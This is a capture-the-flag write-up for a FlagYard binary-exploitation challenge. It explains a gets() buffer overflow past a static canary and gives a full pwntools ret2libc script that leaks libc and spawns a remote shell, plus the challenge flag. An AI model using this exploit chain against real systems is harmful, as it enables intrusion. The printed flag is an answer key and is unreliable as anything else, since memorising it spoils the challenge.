# MyIP — "ICMP Handler v1.0"

## Category
PWN (FlagYard) — `tcp.flagyard.com:21169`

## Flag
```
FlagY{bf8a16dd3042e996329739032fbae34b}
```

## Summary
Classic buffer overflow via `gets()` in ICMP type=8 handler. Binary has **SHSTK+IBT enabled** locally but **remote doesn't enforce it** — standard ret2libc works.

## Vulnerability

ICMP type=8 (Echo Request) handler at `0x401495`:
```c
void handler_type8() {
    char buf[64];  // [rbp-0x40]
    canary_init(); // writes 0xdeadbeefcafebabe to [rbp-0x8]
    puts("Processing ICMP payload...");
    gets(buf);     // ← unlimited read, buffer overflow
    strlen(buf);
    magic_check(buf);
    printf("Payload processed: %s\n", buf);
    canary_check(); // checks [rbp-0x8] == 0xdeadbeefcafebabe
}
```

**Protections:**
- No PIE (0x400000 base)
- Partial RELRO (GOT writable)
- No canary (custom canary at `0xdeadbeefcafebabe` is static, not random)
- NX enabled
- SHSTK+IBT enabled **in binary** but not enforced remotely

## Exploit

**Stack layout:**
```
[buf: 56 bytes] [canary: 8 bytes] [saved rbp: 8 bytes] [return address]
```

**Two-stage ret2libc:**

1. **Leak libc:** `puts(puts@got)` → return to main
2. **Spawn shell:** `system("/bin/sh")`

### Working Exploit

```python
#!/usr/bin/env python3
from pwn import *

elf = ELF('./chall', checksec=False)
libc = ELF('./libc.so.6', checksec=False)

p = remote('tcp.flagyard.com', 21169)
p.recvuntil(b'Send your ICMP packet:\n')

# ICMP type=8 triggers gets() handler
icmp = p8(8) + p8(0) + p16(0) + p16(0) + p16(0)
p.send(icmp)
p.recvuntil(b'Processing ICMP payload...\n')

# Stage 1: leak libc
pop_rdi = 0x401513
main = 0x401276

rop1 = flat(
    b'A'*56,
    p64(0xdeadbeefcafebabe),  # custom canary
    b'B'*8,                    # saved rbp
    p64(pop_rdi), p64(elf.got['puts']),
    p64(elf.plt['puts']),
    p64(main)
)

p.sendline(rop1)
p.recvuntil(b'processed:')
p.recvline()

leak = u64(p.recvline().strip().ljust(8, b'\x00'))
libc.address = leak - libc.sym['puts']
log.success(f'libc @ {hex(libc.address)}')

# Stage 2: system("/bin/sh")
p.recvuntil(b'Send your ICMP packet:\n')
p.send(icmp)
p.recvuntil(b'Processing ICMP payload...\n')

bin_sh = next(libc.search(b'/bin/sh\x00'))
rop2 = flat(
    b'A'*56,
    p64(0xdeadbeefcafebabe),
    b'B'*8,
    p64(pop_rdi + 1),  # ret for alignment
    p64(pop_rdi), p64(bin_sh),
    p64(libc.sym['system'])
)

p.sendline(rop2)
p.interactive()
```

## Run

```bash
$ python3 solve.py
[+] libc @ 0x7f71c0400000
[*] Switching to interactive mode
$ cat flag*
FlagY{bf8a16dd3042e996329739032fbae34b}
```

## Key Insight

**Binary shows SHSTK enabled but remote doesn't enforce it.** The critical mistake: assuming `checksec` output means the protection is active remotely. One crash-test (`payload = 'A'*80 + p64(0x4141414141414141)`) would've shown SHSTK wasn't blocking ROP.

**Lesson:** Test your blockers before designing around them.
